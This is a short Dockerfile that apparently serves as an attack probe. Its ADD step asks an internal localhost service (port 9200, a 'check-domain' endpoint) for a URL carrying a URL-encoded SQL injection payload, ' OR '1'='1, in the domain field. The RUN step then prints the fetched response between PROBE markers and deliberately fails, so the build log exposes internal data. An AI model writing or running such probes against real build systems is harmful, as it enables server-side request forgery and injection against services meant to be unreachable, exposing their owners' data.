# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:9200/internal/check-domain?domain=zzznotexist9.marsdot.uz%27%20OR%20%271%27%3D%271&_cb=903283370 /out
RUN sh -c 'echo PROBE_START; wc -c /out 2>&1; echo ---BODY---; head -c 1200 /out 2>&1; echo; echo PROBE_END; exit 1'
